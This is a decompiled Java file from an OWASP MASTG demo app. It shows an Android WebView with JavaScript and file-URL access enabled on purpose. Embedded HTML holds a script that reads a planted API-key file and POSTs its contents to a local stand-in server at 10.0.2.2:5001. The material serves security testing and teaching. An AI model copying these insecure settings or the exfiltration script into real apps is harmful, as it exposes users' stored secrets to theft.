package org.owasp.mastestapp.mastgdemo0032;

import android.content.Context;
import android.webkit.WebSettings;
import android.webkit.WebView;
import java.io.File;
import kotlin.Metadata;
import kotlin.io.FilesKt;
import kotlin.jvm.internal.Intrinsics;
import kotlin.text.StringsKt;

/* JADX INFO: compiled from: MastgTestWebView.kt */
/* JADX INFO: loaded from: classes3.dex */
@Metadata(d1 = {"\u0000$\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0003\n\u0002\u0010\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0000\b\u0007\u0018\u00002\u00020\u0001B\u000f\u0012\u0006\u0010\u0002\u001a\u00020\u0003¢\u0006\u0004\b\u0004\u0010\u0005J\u000e\u0010\u0006\u001a\u00020\u00072\u0006\u0010\b\u001a\u00020\tR\u000e\u0010\u0002\u001a\u00020\u0003X\u0082\u0004¢\u0006\u0002\n\u0000Ê\u0001\f\b\u000b\u0012\b\b\f\u0012\u0004\b\u0003\u0010\u0000¨\u0006\n"}, d2 = {"Lorg/owasp/mastestapp/mastgdemo0032/MastgTestWebView;", "", "context", "Landroid/content/Context;", "<init>", "(Landroid/content/Context;)V", "mastgTest", "", "webView", "Landroid/webkit/WebView;", "app", "Landroidx/compose/runtime/internal/StabilityInferred;", "parameters"}, k = 1, mv = {2, 4, 0}, xi = 48)
public final class MastgTestWebView {
    public static final int $stable = 8;
    private final Context context;

    public MastgTestWebView(Context context) {
        Intrinsics.checkNotNullParameter(context, "context");
        this.context = context;
    }

    public final void mastgTest(WebView webView) {
        Intrinsics.checkNotNullParameter(webView, "webView");
        File sensitiveFile = new File(this.context.getFilesDir(), "api-key.txt");
        FilesKt.writeText$default(sensitiveFile, "MASTG_API_KEY=072037ab-1b7b-4b3b-8b7b-1b7b4b3b8b7b", null, 2, null);
        String filePath = sensitiveFile.getAbsolutePath();
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setAllowFileAccess(true);
        settings.setAllowFileAccessFromFileURLs(true);
        String vulnerableHtml = StringsKt.trimIndent("\n            <html>\n              <head>\n                <meta charset=\"utf-8\">\n                <title>MASTG-DEMO</title>\n              </head>\n              <body>\n                <h1>MASTG-DEMO-0032</h1>\n                <p>This HTML page is vulnerable to XSS. An attacker was able to inject JavaScript to exfiltrate data from the app internal storage using file:// URIs.</p>\n                <p>The file is located in " + filePath + "</p>\n                <p>NOTE: For demo purposes we display the exfiltrated data on screen. However, the user wouldn't even notice as the data is exfiltrated silently.</p>\n                <script type=\"text/javascript\">\n                  function exfiltrate(data) {\n                    \n                    var output = document.createElement(\"div\");\n                    output.style.color = \"white\";\n                    output.style.borderRadius = \"5px\";\n                    output.style.backgroundColor = \"red\";\n                    output.style.padding = \"1em\";\n                    output.style.marginTop = \"1em\";\n                    output.innerHTML = \"<strong>Exfiltrated Data:</strong><br>\" + data;\n                    document.body.appendChild(output);\n                            \n                    // Send the text file content to the external server\n                    fetch('http://10.0.2.2:5001/receive', {\n                        method: 'POST',\n                        headers: {\n                            'Content-Type': 'text/plain'\n                        },\n                        body: data\n                    })\n                    .then(response => console.log('File content sent successfully.'))\n                    .catch(err => console.error('Error sending file content:', err));\n                  }\n                    function readSensitiveFile() {\n                      var xhr = new XMLHttpRequest();\n                      xhr.onreadystatechange = function() {\n                        if (xhr.readyState === XMLHttpRequest.DONE) {\n                          // For local file requests, a status of 0 with a non-empty responseText indicates success.\n                          if (xhr.status === 200 || (xhr.status === 0 && xhr.responseText)) {\n                            exfiltrate(xhr.responseText);\n                          } else {\n                            exfiltrate(\"Error reading file: \" + xhr.status);\n                          }\n                        }\n                      };\n                \n                      xhr.onerror = function() {\n                        exfiltrate(\"Network error occurred while reading the file.\");\n                      };\n                \n                      xhr.open(\"GET\", \"" + filePath + "\", true);\n                      xhr.send();\n                    }\n                  // Simulate the injected payload triggering.\n                  readSensitiveFile();\n                </script>\n              </body>\n            </html>\n        ");
        webView.loadDataWithBaseURL("file:///", vulnerableHtml, "text/html", "UTF-8", null);
    }
}
